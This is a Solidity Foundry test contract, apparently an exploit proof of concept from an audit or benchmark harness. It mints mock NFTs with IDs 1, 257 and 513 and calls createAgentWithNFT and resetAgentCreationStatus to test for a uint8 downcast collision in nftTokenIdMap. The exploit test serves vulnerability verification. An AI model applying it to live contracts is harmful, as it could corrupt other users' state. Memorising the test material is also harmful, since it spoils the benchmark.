// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9105_L10b1_r4 is ExhibitHarness {
    MockERC721 nft;
    address attacker = address(0xA11CE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(attacker, 257);
        nft.mint(attacker, 513);

        vm.startPrank(attacker);
        bytes32 r1 = blueprint.createAgentWithNFT(bytes32(uint256(1)), "prop", address(0), "url", 1);
        require(r1 != bytes32(0), "first call failed");
        // Status.Pickup == 2
        assertEq(uint256(blueprint.nftTokenIdMap(1)), 2, "slot 1 not Pickup");

        (bool ok2,) = address(blueprint).call(
            abi.encodeWithSelector(
                bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
                bytes32(uint256(2)),
                "prop",
                address(0),
                "url",
                257
            )
        );
        // If a uint8 downcast existed, tokenId 257 would collide with slot 1 and revert.
        assertFalse(ok2, "no downcast: X+256 succeeded");
        vm.stopPrank();

        // resetAgentCreationStatus(attacker, 257) should clear slot 257, not slot 1.
        blueprint.resetAgentCreationStatus(attacker, 257);
        assertEq(uint256(blueprint.nftTokenIdMap(1)), 0, "no downcast: slot 1 still Pickup");
    }
}
